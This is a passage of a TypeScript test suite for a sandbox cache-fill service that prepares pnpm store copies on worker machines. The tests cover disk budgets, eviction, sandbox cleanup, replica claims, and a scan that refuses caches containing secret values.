      expect(behind.opts?.volumes?.[0]?.key).toBe(
        key(Number(first?.generation)),
      );
      // One that changes the cache's command: made again under the chat.
      const changed = await publish(manifest(`${FILL} --prod`), "applied");
      try {
        const remade = await workspace(lease.id);
        expect(outcomes(remade.prepared)).toEqual(["filled"]);
        const [latest] = await rowsOf(lease.id);
        expect(latest).toMatchObject({
          status: "succeeded",
          commit_sha: changed,
        });
        expect(latest?.declaration_digest).not.toBe(first?.declaration_digest);
        expect(fake.commands.some((c) => c.command === `${FILL} --prod`)).toBe(
          true,
        );
      } finally {
        await db!
          .deleteFrom("published_revisions")
          .where("commit_sha", "=", changed)
          .execute();
      }
    } finally {
      await db!
        .deleteFrom("published_revisions")
        .where("commit_sha", "=", merged)
        .execute();
      await publish(manifest(FILL));
    }
  });

  it("starts without the cache where the machine's disk has no room for it, filling nothing", async () => {
    const { lease, fake } = await addMachine("g");
    const gib = 1024 ** 3;
    await db!
      .updateTable("worker_nodes")
      .set({
        disk: JSON.stringify({
          path: "/",
          totalBytes: 100 * gib,
          freeBytes: 10 * gib + 1024 ** 2,
          floorBytes: 10 * gib,
          criticalBytes: 5 * gib,
          measuredAt: new Date().toISOString(),
        }),
      })
      .where("id", "=", lease.id)
      .execute();
    const chat = await workspace(lease.id);
    expect(chat.prepared[0]).toMatchObject({ outcome: "no-room" });
    // The agent is told why.
    expect(
      await cacheNote({
        db: db!,
        allocation: chat.allocation,
        prepared: chat.prepared,
      }),
    ).toContain("no room for the cache's 4 MiB");
    expect(await rowsOf(lease.id)).toEqual([]);
    expect(fake.created).toHaveLength(1);
  });

  it("makes a workflow run's copies as its sandbox is made, through its Allocation", async () => {
    const { lease, fake } = await addMachine("run");
    const allocation = await admitted(lease.id);
    const entry = machines.get(lease.id);
    const handle = await allocationSandboxProvider({
      db: db!,
      allocation,
      provider: fake.provider,
      workerLeaseToken: entry?.lease.token,
      prepareCaches: () => fills.prepareCaches({ allocation, reason: "run" }),
    }).createSandbox({});
    const [row] = await rowsOf(lease.id);
    expect(row).toMatchObject({
      status: "succeeded",
      reason: "run",
      allocation_id: allocation.id,
    });
    expect(fake.events.at(-1)).toBe(`create ${handle.providerId}`);
    expect(fake.created.at(-1)?.opts.volumes).toEqual([
      {
        key: key(Number(row?.generation)),
        path: "~/.pnpm-store",
        readOnly: true,
      },
    ]);
  });

  it("stops a fill whose Allocation its next step finds released, publishing nothing, which is no failure of its own", async () => {
    const { lease, fake } = await addMachine("h");
    const allocation = await admitted(lease.id);
    fake.behavior.duringFill = async () => {
      await allocations().release({
        identity: ada,
        allocationId: allocation.id,
        reason: "retired",
      });
    };
    // No check runs while this fill does, so its next step is what finds
    // the release. One that ran first ends it the same way (below, "stops
    // a fill's command once the work gives its Allocation back").
    const stepsOnly = new CacheFillsService({
      ...fillDeps,
      allocationCheckMs: 60 * 60_000,
    });
    const prepared = await stepsOnly.prepareCaches({
      allocation,
      reason: "chat",
    });
    expect(prepared).toEqual([
      { cache: "pnpm", outcome: "failed", error: CACHE_FILL_STOPPED },
    ]);
    expect((await rowsOf(lease.id))[0]).toMatchObject({
      status: "failed",
      error: CACHE_FILL_STOPPED,
    });
    const fillSandbox = fake.created.find(
      (entry) => entry.opts.labels?.purpose === "cache-fill",
    );
    expect(fake.destroyed).toContain(fillSandbox?.id);
    // Nothing was checked or published.
    expect(fake.created.some((entry) => entry.opts.internal)).toBe(false);
    // Not counted against the cache: the next work there tries at once.
    fake.behavior.duringFill = async () => {};
    expect(outcomes((await workspace(lease.id)).prepared)).toEqual(["filled"]);
  });

  it("ends a fill an earlier holder left running, removes its sandbox and retires its generation", async () => {
    const { lease, fake } = await addMachine("i");
    await workspace(lease.id);
    const live = Number((await rowsOf(lease.id))[0]?.generation);
    // Its replica stopped mid-fill, leaving the row, its sandbox and its
    // generation; nobody holds its claim.
    await db!
      .insertInto("environment_cache_fills")
      .values({
        tenant_id: tenantId,
        project_id: projectId,
        environment_name: "review",
        cache_name: "pnpm",
        worker_node_id: lease.id,
        commit_sha: published,
        reason: "chat",
        status: "running",
        generation: "901",
        sandbox_id: "i-left-fill",
        sandbox_creation_started: true,
      })
      .execute();
    // The copy is a day old, so the next chat makes it again.
    await db!
      .updateTable("environment_cache_fills")
      .set({
        finished_at: sql<Date>`now() - interval '25 hours'`,
        commit_sha: "f".repeat(40),
      })
      .where("status", "=", "succeeded")
      .where("worker_node_id", "=", lease.id)
      .execute();
    const chat = await workspace(lease.id);
    expect(outcomes(chat.prepared)).toEqual(["filled"]);
    const left = (await rowsOf(lease.id)).find(
      (row) => row.generation === "901",
    );
    expect(left).toMatchObject({
      status: "failed",
      error: CACHE_FILL_STOPPED,
      sandbox_id: null,
    });
    expect(fake.destroyed).toContain("i-left-fill");
    expect(
      fake.commands.some(
        (command) =>
          command.sandboxId === "i-left-fill" &&
          command.command.includes("-exec rm -rf {} +"),
      ),
    ).toBe(true);
    expect(chat.opts?.volumes?.[0]?.retire).toEqual(
      expect.arrayContaining([key(901), key(live)]),
    );
  });

  it("ends a fill nobody holds on a pass, and removes the sandboxes stopped fills left once their machine answers", async () => {
    const { lease, fake } = await addMachine("j");
    await db!
      .insertInto("environment_cache_fills")
      .values([
        {
          tenant_id: tenantId,
          project_id: projectId,
          environment_name: "review",
          cache_name: "pnpm",
          worker_node_id: lease.id,
          commit_sha: published,
          reason: "chat",
          status: "running",
          generation: "950",
          sandbox_id: "j-left-fill",
          sandbox_creation_started: true,
        },
        {
          tenant_id: tenantId,
          project_id: projectId,
          environment_name: "review",
          cache_name: "other",
          worker_node_id: lease.id,
          commit_sha: published,
          reason: "chat",
          status: "failed",
          generation: "951",
          check_sandbox_id: "j-left-helper",
        },
      ])
      .execute();
    // The machine cannot be reached: the rows keep their sandboxes.
    const entry = machines.get(lease.id);
    machines.delete(lease.id);
    await fills.dispatch();
    expect((await rowsOf(lease.id)).map((row) => row.status).sort()).toEqual([
      "failed",
      "failed",
    ]);
    expect(fake.destroyed).toEqual([]);
    if (entry) machines.set(lease.id, entry);
    await fills.dispatch();
    expect([...fake.destroyed].sort()).toEqual([
      "j-left-fill",
      "j-left-helper",
    ]);
    expect(
      (await rowsOf(lease.id)).every(
        (row) => row.sandbox_id === null && row.check_sandbox_id === null,
      ),
    ).toBe(true);
  });

  it("keeps a fill's sandbox on its row when it could not be removed, for the sweep", async () => {
    const { lease, fake } = await addMachine("k");
    fake.behavior.fillExit = 1;
    let refuse = true;
    fake.behavior.onDestroy = async (id) => {
      if (refuse && id.startsWith("k-")) throw new Error("machine busy");
    };
    const chat = await workspace(lease.id);
    expect(outcomes(chat.prepared)).toEqual(["failed"]);
    const [row] = await rowsOf(lease.id);
    expect(row?.sandbox_creation_started).toBe(true);
    expect(row?.sandbox_id).toMatch(/^k-sandbox-/);
    refuse = false;
    await fills.dispatch();
    expect(fake.destroyed).toContain(row?.sandbox_id);
    expect((await rowsOf(lease.id))[0]?.sandbox_id).toBeNull();
  });

  it("forgets a copy its machine lost, and the next chat makes it again, telling the agent meanwhile", async () => {
    const { lease, fake } = await addMachine("l");
    await workspace(lease.id);
    const [copy] = await rowsOf(lease.id);
    fake.behavior.lost.add(key(Number(copy?.generation)));
    const lost = await admitted(lease.id);
    const made = await sandboxOf(lost);
    expect(made.opts?.volumes).toHaveLength(1);
    expect((await rowsOf(lease.id))[0]?.status).toBe("evicted");
    expect(await cacheNote({ db: db!, allocation: lost })).toContain(
      "this machine has no copy",
    );
    expect(outcomes((await workspace(lease.id)).prepared)).toEqual(["filled"]);
  });

  it("evicts a copy nobody mounted for the retention period", async () => {
    const { lease } = await addMachine("m");
    await workspace(lease.id);
    await db!
      .updateTable("environment_cache_fills")
      .set({ last_used_at: sql<Date>`now() - interval '31 days'` })
      .where("worker_node_id", "=", lease.id)
      .execute();
    await fills.dispatch();
    expect((await rowsOf(lease.id))[0]?.status).toBe("evicted");
    // Never mounted again: the next chat makes a new one.
    const after = await workspace(lease.id);
    expect(outcomes(after.prepared)).toEqual(["filled"]);
  });

  it("refuses a cache on a machine whose provider cannot keep it read only, and fills nothing there", async () => {
    const { lease, fake } = await addMachine("n", {
      capabilities: [SANDBOX_CAPABILITIES.images, SANDBOX_CAPABILITIES.volumes],
    });
    const allocation = await admitted(lease.id);
    expect(await fills.prepareCaches({ allocation, reason: "chat" })).toEqual(
      [],
    );
    expect(fake.created).toEqual([]);
    await db!
      .insertInto("environment_cache_fills")
      .values({
        tenant_id: tenantId,
        project_id: projectId,
        environment_name: "review",
        cache_name: "pnpm",
        worker_node_id: lease.id,
        reason: "chat",
        status: "succeeded",
        generation: "5",
      })
      .execute();
    await expect(sandboxOf(allocation)).rejects.toThrow(
      "cannot keep a cache read only",
    );
  });

  it("refuses to publish a generation that holds a setup secret's value", async () => {
    const { lease, fake } = await addMachine("o");
    fake.behavior.scanFinds = "NPM_TOKEN\n";
    const chat = await workspace(lease.id);
    expect(chat.prepared[0]).toMatchObject({
      outcome: "failed",
      error: expect.stringContaining("holds the value of NPM_TOKEN"),
    });
    // Searched from the helper, never the fill's sandbox, with the value's
    // forms in a file, never in a command line; and the message masks it.
    const scan = fake.commands.find((c) => c.command.includes("grep -rqF -f"));
    const helper = fake.created.find(
      (entry) => entry.opts.labels?.purpose === "cache-check",
    );
    expect(scan?.sandboxId).toBe(helper?.id);
    expect(scan?.command).not.toContain(TOKEN);
    expect(
      fake.uploads.find((upload) => upload.sandboxId === helper?.id)?.files
        .NPM_TOKEN,
    ).toContain(Buffer.from(TOKEN).toString("base64"));
    expect(chat.opts?.volumes ?? []).toEqual([]);
  });

  it("records its check helper on the fill while it runs", async () => {
    const { lease, fake } = await addMachine("p");
    const seen: Array<string | null> = [];
    fake.behavior.onCommand = async (sandboxId, command) => {
      if (!command.includes("du -sk")) return;
      const [row] = await rowsOf(lease.id);
      seen.push(row?.check_sandbox_id === sandboxId ? "recorded" : null);
    };
    await workspace(lease.id);
    expect(seen).toEqual(["recorded"]);
    expect((await rowsOf(lease.id))[0]?.check_sandbox_id).toBeNull();
  });

  it("empties a generation the checks refuse and retires it", async () => {
    const { lease, fake } = await addMachine("q");
    fake.behavior.sizeKib = 5 * 1024;
    fake.commands.length = 0;
    const chat = await workspace(lease.id);
    const [refused] = await rowsOf(lease.id);
    expect(refused?.error).toContain("its limit is 4 MiB");
    expect(chat.opts?.volumes ?? []).toEqual([]);
    const emptier = fake.created.find(
      (entry) =>
        entry.opts.internal === true &&
        entry.opts.volumes?.[0]?.readOnly === undefined,
    );
    expect(emptier?.opts.volumes).toEqual([
      { key: key(Number(refused?.generation)), path: "/work-cache-check" },
    ]);
    expect(
      fake.commands.some(
        (command) =>
          command.sandboxId === emptier?.id &&
          command.command.includes("-exec rm -rf {} +"),
      ),
    ).toBe(true);
    // The next fill, past the bound, publishes, and its mount retires it.
    fake.behavior.sizeKib = 2048;
    await db!
      .updateTable("environment_cache_fills")
      .set({ finished_at: sql<Date>`now() - interval '1 hour'` })
      .where("id", "=", refused?.id ?? "")
      .execute();
    const next = await workspace(lease.id);
    expect(next.opts?.volumes?.[0]).toMatchObject({
      retire: expect.arrayContaining([key(Number(refused?.generation))]),
    });
  });

  it("fills and checks a cache in single containers where the Environment runs commands apart", async () => {
    const { lease, fake } = await addMachine("apart", {
      capabilities: [...capabilities, SANDBOX_CAPABILITIES.separateCommands],
    });
    const apart = await publish(manifest(FILL, { separate: true }), "applied");
    try {
      // A review's workspace for a harness in its sandbox is a pair (ADR
      // 0332); its caches' fill and check are one container each.
      const chat = await workspace(lease.id, { harnessInSandbox: true });
      expect(chat.opts?.separateCommands).toBeDefined();
      expect(outcomes(chat.prepared)).toEqual(["filled"]);
      const fillSandbox = fake.created.find(
        (entry) => entry.opts.labels?.purpose === "cache-fill",
      );
      const helper = fake.created.find(
        (entry) => entry.opts.labels?.purpose === "cache-check",
      );
      expect(fillSandbox?.opts.separateCommands).toBeUndefined();
      expect(helper?.opts.separateCommands).toBeUndefined();
      expect((await rowsOf(lease.id))[0]?.commit_sha).toBe(apart);
      expect(SEPARATE_AGENT_DEFAULT_RESOURCES.memoryMb).toBeGreaterThan(0);
    } finally {
      await db!
        .deleteFrom("published_revisions")
        .where("commit_sha", "=", apart)
        .execute();
      await publish(manifest(FILL));
    }
  });

  it("fills nothing on a machine that does not take the project's own work, such as a member's (ADR 0372)", async () => {
    const { lease, fake } = await addMachine("member");
    untrusted.add(lease.id);
    const chat = await workspace(lease.id);
    expect(chat.prepared).toEqual([
      {
        cache: "pnpm",
        outcome: "failed",
        error: expect.stringContaining("does not take the project's own work"),
      },
    ]);
    // No fill sandbox, no command, nothing written that the store could
    // be offered.
    expect(
      fake.created.filter(
        (entry) => entry.opts.labels?.purpose === "cache-fill",
      ),
    ).toEqual([]);
    expect(fake.commands.some((command) => command.command === FILL)).toBe(
      false,
    );
    expect(
      (await rowsOf(lease.id)).filter((row) => row.status === "succeeded"),
    ).toEqual([]);
  });

  it("gives a machine kept for a chat key the setup's secrets for its fill, though it runs plain containers", async () => {
    const { lease, fake } = await addMachine("keyed-runc", {
      isolation: "process",
      keyed: true,
    });
    expect(outcomes((await workspace(lease.id)).prepared)).toEqual(["filled"]);
    expect(
      fake.commands.find((command) => command.command === FILL)?.env,
    ).toEqual({ NPM_TOKEN: TOKEN });
    // One shared by others' work gets none.
    const shared = await addMachine("shared-runc", { isolation: "process" });
    expect(outcomes((await workspace(shared.lease.id)).prepared)).toEqual([
      "filled",
    ]);
    expect(
      shared.fake.commands.find((command) => command.command === FILL)?.env ??
        {},
    ).toEqual({});
  });

  it("answers only once a fill whose claim was lost has ended and its sandbox is gone", async () => {
    const { lease, fake } = await addMachine("lost", { processes: true });
    const allocation = await admitted(lease.id);
    let settled = false;
    let settledAtDestroy: boolean | undefined;
    fake.behavior.onDestroy = async (id) => {
      if (id === fillSandbox()?.id) settledAtDestroy = settled;
    };
    const fillSandbox = () =>
      fake.created.find((entry) => entry.opts.labels?.purpose === "cache-fill");
    const preparing = fills
      .prepareCaches({ allocation, reason: "chat" })
      .finally(() => {
        settled = true;
      });
    // Another replica takes the claim while the fill command runs.
    await fake.fillProcess.started.opened;
    await db!
      .updateTable("replica_claims")
      .set({
        holder: "another-replica",
        expires_at: sql<Date>`now() + interval '1 hour'`,
      })
      .where("name", "like", "cache-fill:%")
      .where("name", "like", `%:${lease.id}`)
      .execute();
    await fake.fillProcess.killed.opened;
    expect(await preparing).toEqual([
      { cache: "pnpm", outcome: "failed", error: CACHE_FILL_STOPPED },
    ]);
    // The command was stopped and the fill's sandbox removed before the
    // work could make its own.
    expect(settledAtDestroy).toBe(false);
    expect(fake.destroyed).toContain(fillSandbox()?.id);
    await db!
      .deleteFrom("replica_claims")
      .where("holder", "=", "another-replica")
      .execute();
  });

  it("stops a fill's command once the work gives its Allocation back, without waiting for the command's next step", async () => {
    const { lease, fake } = await addMachine("released", { processes: true });
    const allocation = await admitted(lease.id);
    const preparing = fills.prepareCaches({ allocation, reason: "run" });
    await fake.fillProcess.started.opened;
    await allocations().release({
      identity: ada,
      allocationId: allocation.id,
      reason: "retired",
    });
    await fake.fillProcess.killed.opened;
    expect(await preparing).toEqual([
      { cache: "pnpm", outcome: "failed", error: CACHE_FILL_STOPPED },
    ]);
    expect((await rowsOf(lease.id))[0]).toMatchObject({
      status: "failed",
      reason: "run",
      error: CACHE_FILL_STOPPED,
    });
  });

  it("waits while another holder makes the copy, and stops waiting when its own work ends", async () => {
    const { lease, fake } = await addMachine("waits");
    // Another holder, alive, keeps the claim.
    await db!
      .insertInto("replica_claims")
      .values({
        name: `cache-fill:${projectId}:review:pnpm:${lease.id}`,
        holder: "another-replica",
        expires_at: sql<Date>`now() + interval '1 hour'`,
      })
      .execute();
    try {
      const stop = new AbortController();
      const phases = recorder();
      const waiting = gate();
      phases.hear(() => waiting.open());
      const preparing = fills.prepareCaches({
        allocation: await admitted(lease.id),
        reason: "chat",
        phases: phases.timer,
        signal: stop.signal,
      });
      await waiting.opened;
      stop.abort(new Error("The turn was cancelled"));
      await expect(preparing).rejects.toThrow("The turn was cancelled");
      expect(phases.entries).toEqual([
        { phase: "cache.fill", cache: "pnpm", outcome: "failed", ended: true },
      ]);
      expect(await rowsOf(lease.id)).toEqual([]);
      expect(fake.created).toEqual([]);
    } finally {
      await db!
        .deleteFrom("replica_claims")
        .where("holder", "=", "another-replica")
        .execute();
    }
  });

  it("costs only the cache when something unexpected fails, and ends its phase", async () => {
    const { lease, fake } = await addMachine("unexpected");
    admission.check = () => {
      throw new Error("The placement service did not answer");
    };
    const phases = recorder();
    const chat = await workspace(lease.id, { phases: phases.timer });
    expect(chat.prepared).toEqual([
      {
        cache: "pnpm",
        outcome: "failed",
        error: "The placement service did not answer",
      },
    ]);
    expect(phases.entries).toEqual([
      { phase: "cache.fill", cache: "pnpm", outcome: "failed", ended: true },
    ]);
    // The chat's sandbox was made all the same.
    expect(fake.created).toHaveLength(1);
  });

  it("keeps a fill whose sandbox's create was never answered, for the machine to be asked about it", async () => {
    const { lease } = await addMachine("unanswered");
    const old = sql<Date>`now() - interval '40 days'`;
    await db!
      .insertInto("environment_cache_fills")
      .values([
        {
          tenant_id: tenantId,
          project_id: projectId,
          environment_name: "review",
          cache_name: "pnpm",
          worker_node_id: lease.id,
          reason: "chat",
          status: "failed",
          generation: "970",
          sandbox_creation_started: true,
          finished_at: old,
          created_at: old,
        },
        {
          tenant_id: tenantId,
          project_id: projectId,
          environment_name: "review",
          cache_name: "pnpm",
          worker_node_id: lease.id,
          reason: "chat",
          status: "failed",
          generation: "971",
          finished_at: old,
          created_at: old,
        },
      ])
      .execute();
    await fills.dispatch();
    expect((await rowsOf(lease.id)).map((row) => row.generation)).toEqual([
      "970",
    ]);
  });

  it("sweeps the rows tried longest ago first, so machines that do not answer hold no others back", async () => {
    const away = await addMachine("away");
    const here = await addMachine("here");
    const row = (
      node: string,
      sandbox: string,
      generation: string,
      sweptMinutesAgo: number,
    ) => ({
      tenant_id: tenantId,
      project_id: projectId,
      environment_name: "review",
      cache_name: "pnpm",
      worker_node_id: node,
      reason: "chat",
      status: "failed",
      generation,
      sandbox_id: sandbox,
      sandbox_creation_started: true,
      swept_at: sql<Date>`now() - make_interval(mins => ${sweptMinutesAgo})`,
    });
    // Eight rows a machine that does not answer left, tried a minute ago,
    // and one an answering machine left, tried longer ago.
    await db!
      .insertInto("environment_cache_fills")
      .values([
        ...Array.from({ length: 8 }, (_, index) =>
          row(away.lease.id, `away-${index}`, String(980 + index), 1),
        ),
        row(here.lease.id, "here-left", "990", 10),
      ])
      .execute();
    const entry = machines.get(away.lease.id);
    machines.delete(away.lease.id);
    try {
      await fills.dispatch();
      expect(here.fake.destroyed).toContain("here-left");
    } finally {
      if (entry) machines.set(away.lease.id, entry);
    }
  });

  it("ends a retired machine's running fills and forgets their sandboxes", async () => {
    const { lease } = await addMachine("retired");
    await db!
      .insertInto("environment_cache_fills")
      .values({
        tenant_id: tenantId,
        project_id: projectId,
        environment_name: "review",
        cache_name: "pnpm",
        worker_node_id: lease.id,
        reason: "chat",
        status: "running",
        generation: "995",
        sandbox_id: "retired-fill",
        sandbox_creation_started: true,
      })
      .execute();
    await retireNodeWork({ db: db!, nodeId: lease.id, reason: "lost" });
    expect((await rowsOf(lease.id))[0]).toMatchObject({
      status: "failed",
      error: CACHE_FILL_STOPPED,
      sandbox_id: null,
      sandbox_creation_started: false,
    });
  });

  it("leaves a fill whose create's answer was lost asked about by its own label (ADRs 0372, 0373)", async () => {
    const { lease, fake } = await addMachine("lost-create");
    fake.behavior.loseFillCreate = true;
    const chat = await workspace(lease.id);
    expect(outcomes(chat.prepared)).toEqual(["failed"]);
    const [row] = await rowsOf(lease.id);
    // The create was asked, and nothing answered which sandbox it made.
    expect(row).toMatchObject({
      status: "failed",
      sandbox_creation_started: true,
      sandbox_id: null,
    });
    // The machine holds it under the fill's own label, and under no
    // Allocation's: asking by `fill` finds it, as the machine's lookup
    // does (ADR 0373), and the chat's own sandbox is never taken for it.
    const byFill = fake.created.filter(
      (entry) => entry.opts.labels?.fill === row?.id,
    );
    expect(byFill).toHaveLength(1);
    expect(byFill[0]?.opts.labels).toEqual({
      purpose: "cache-fill",
      fill: row?.id,
      fillFor: chat.allocation.id,
      projectId,
    });
    // The one sandbox carrying the Allocation's id is the chat's own.
    expect(
      fake.created
        .filter(
          (entry) => entry.opts.labels?.allocationId === chat.allocation.id,
        )
        .map((entry) => entry.id),
    ).toEqual([chat.sandboxId]);
    // Kept past retention until the machine is asked about it.
    await db!
      .updateTable("environment_cache_fills")
      .set({ finished_at: sql<Date>`now() - interval '40 days'` })
      .where("id", "=", row?.id ?? "")
      .execute();
    await fills.dispatch();
    expect(await rowsOf(lease.id)).toHaveLength(1);
  });

  /** Report a fresh disk for a machine: `budgetMb` above its floor. */
  const reportDisk = (node: string, budgetMb: number) => {
    const gib = 1024 ** 3;
    const total = 20 * gib;
    return db!
      .updateTable("worker_nodes")
      .set({
        disk: JSON.stringify({
          path: "/",
          totalBytes: total,
          freeBytes: total,
          floorBytes: total - budgetMb * 1024 ** 2,
          criticalBytes: gib,
          measuredAt: new Date().toISOString(),
        }),
      })
      .where("id", "=", node)
      .execute();
  };
  const storageOn = async (node: string) =>
    (await workerUsage({ db: db!, nodeId: node })).storageMb;
  /** An Allocation of the review Environment that reserves `storageMb`. */
  const reserving = async (node: string, storageMb: number) => {
    const { policy } = await admitted(node);
    return allocations().create({
      identity: ada,
      projectId,
      environmentName: "review",
      workloadKind: "agent",
      rootWorkloadId: randomUUID(),
      workerNodeId: node,
      policy: {
        ...policy,
        requirements: {
          ...policy.requirements,
          resources: { ...policy.requirements.resources, storageMb },
        },
      },
    });
  };

  it("holds the cache's size on its machine while the fill runs, so admission cannot count on the same room (ADR 0372)", async () => {
    const { lease, fake } = await addMachine("holds");
    // Ten MiB above the floor: the 4 MiB cache and 8 MiB of a workspace
    // fit one at a time, never together.
    await reportDisk(lease.id, 10);
    const inventory = () =>
      nodes.workspaces({
        tenantId,
        authorityId: "caches-holds",
        nodeId: lease.id,
      });
    const during: Array<{
      storage: number;
      shown: number[];
      admitted: boolean;
    }> = [];
    fake.behavior.duringFill = async () => {
      during.push({
        storage: await storageOn(lease.id),
        // The operator's inventory shows a running fill's room on its
        // workspace, apart from the workspace's own.
        shown: (await inventory())
          .map((entry) => entry.cacheFillStorageMb)
          .filter((held) => held > 0),
        admitted: await reserving(lease.id, 8).then(
          () => true,
          (error: unknown) => {
            if (error instanceof EnvironmentCapacityError) return false;
            throw error;
          },
        ),
      });
    };
    const chat = await workspace(lease.id);
    expect(outcomes(chat.prepared)).toEqual(["filled"]);
    expect(during).toEqual([{ storage: 4, shown: [4], admitted: false }]);
    // Settled, it holds nothing: the same workspace fits now, and the
    // chat's own Allocation never changed.
    expect((await rowsOf(lease.id))[0]).toMatchObject({
      status: "succeeded",
      reserved_mb: 4,
    });
    expect(await storageOn(lease.id)).toBe(0);
    await expect(reserving(lease.id, 8)).resolves.toMatchObject({
      status: "active",
    });
    const own = await db!
      .selectFrom("execution_allocations")
      .select("reserved_storage_mb")
      .where("id", "=", chat.allocation.id)
      .executeTakeFirstOrThrow();
    expect(own.reserved_storage_mb).toBe(0);
    expect(
      (await inventory()).find((entry) => entry.id === chat.allocation.id),
    ).toMatchObject({ storageMb: 0, cacheFillStorageMb: 0 });
  });

  it("refuses a fill the machine's budget cannot take beside another running fill: no fill sandbox, nothing more held", async () => {
    const { lease, fake } = await addMachine("small-budget");
    // Ten MiB of budget and the whole disk free, so the measured free
    // space alone would take the 4 MiB cache: only what another running
    // fill holds (8 MiB, for another cache, under a live Allocation) leaves
    // too little budget.
    await reportDisk(lease.id, 10);
    const other = await admitted(lease.id);
    await db!
      .insertInto("environment_cache_fills")
      .values({
        tenant_id: tenantId,
        project_id: projectId,
        environment_name: "review",
        cache_name: "other",
        worker_node_id: lease.id,
        reason: "chat",
        status: "running",
        generation: "997",
        allocation_id: other.id,
        reserved_mb: 8,
      })
      .execute();
    expect(await storageOn(lease.id)).toBe(8);
    const chat = await workspace(lease.id);
    expect(chat.prepared[0]).toMatchObject({ outcome: "no-room" });
    expect(
      fake.created.filter(
        (entry) => entry.opts.labels?.purpose === "cache-fill",
      ),
    ).toEqual([]);
    expect(
      (await rowsOf(lease.id)).filter((row) => row.cache_name === "pnpm"),
    ).toEqual([]);
    expect(await storageOn(lease.id)).toBe(8);
  });

  it("gives the room back however a fill ends: failed, its work ending, or found dead past its work", async () => {
    const { lease, fake } = await addMachine("gives-back", { processes: true });
    await reportDisk(lease.id, 100);
    // Failed.
    const failing = await addMachine("gives-back-failing");
    await reportDisk(failing.lease.id, 100);
    failing.fake.behavior.fillExit = 1;
    const seen: number[] = [];
    failing.fake.behavior.duringFill = async () => {
      seen.push(await storageOn(failing.lease.id));
    };
    expect(outcomes((await workspace(failing.lease.id)).prepared)).toEqual([
      "failed",
    ]);
    expect(seen).toEqual([4]);
    expect(await storageOn(failing.lease.id)).toBe(0);
    // The work ends while its fill runs.
    const allocation = await admitted(lease.id);
    const preparing = fills.prepareCaches({ allocation, reason: "chat" });
    await fake.fillProcess.started.opened;
    expect(await storageOn(lease.id)).toBe(4);
    await allocations().release({
      identity: ada,
      allocationId: allocation.id,
      reason: "retired",
    });
    await fake.fillProcess.killed.opened;
    await preparing;
    expect(await storageOn(lease.id)).toBe(0);
    // A fill a dead process left running holds nothing once its work gave
    // its capacity back, and nothing once a pass ends it.
    const dead = await admitted(lease.id);
    await db!
      .insertInto("environment_cache_fills")
      .values({
        tenant_id: tenantId,
        project_id: projectId,
        environment_name: "review",
        cache_name: "pnpm",
        worker_node_id: lease.id,
        reason: "chat",
        status: "running",
        generation: "996",
        allocation_id: dead.id,
        reserved_mb: 4,
      })
      .execute();
    expect(await storageOn(lease.id)).toBe(4);
    await db!
      .updateTable("execution_allocations")
      .set({ capacity_released_at: sql<Date>`now()` })
      .where("id", "=", dead.id)
      .execute();
    expect(await storageOn(lease.id)).toBe(0);
    await db!
      .updateTable("execution_allocations")
      .set({ capacity_released_at: null })
      .where("id", "=", dead.id)
      .execute();
    expect(await storageOn(lease.id)).toBe(4);
    await fills.dispatch();
    expect(
      (await rowsOf(lease.id)).find((row) => row.generation === "996")?.status,
    ).toBe("failed");
    expect(await storageOn(lease.id)).toBe(0);
  });

  it("asks a workflow for caches:write to prepare a machine, and offers no fill of its own", async () => {
    const capability = environmentsCapability({
      machinePreparations: () => undefined,
      authorize: async (context) => context.caller,
    });
    expect(capability.calls?.fillCache).toBeUndefined();
    const context: HostCallContext = {
      caller: projectPrincipalIdentity({
        tenantId,
        projectId,
        environment: "review",
        workflowName: "deploy",
        permissions: [],
      }),
      projectId,
      runId: randomUUID(),
      workflowName: "deploy",
      signal: new AbortController().signal,
      deadlineAt: new Date(Date.now() + 60_000).toISOString(),
    };
    await expect(
      capability.calls?.prepareMachine?.(context, {
        environment: "review",
        machine: "m",
      }),
    ).rejects.toBeInstanceOf(AccessDeniedError);
  });
});
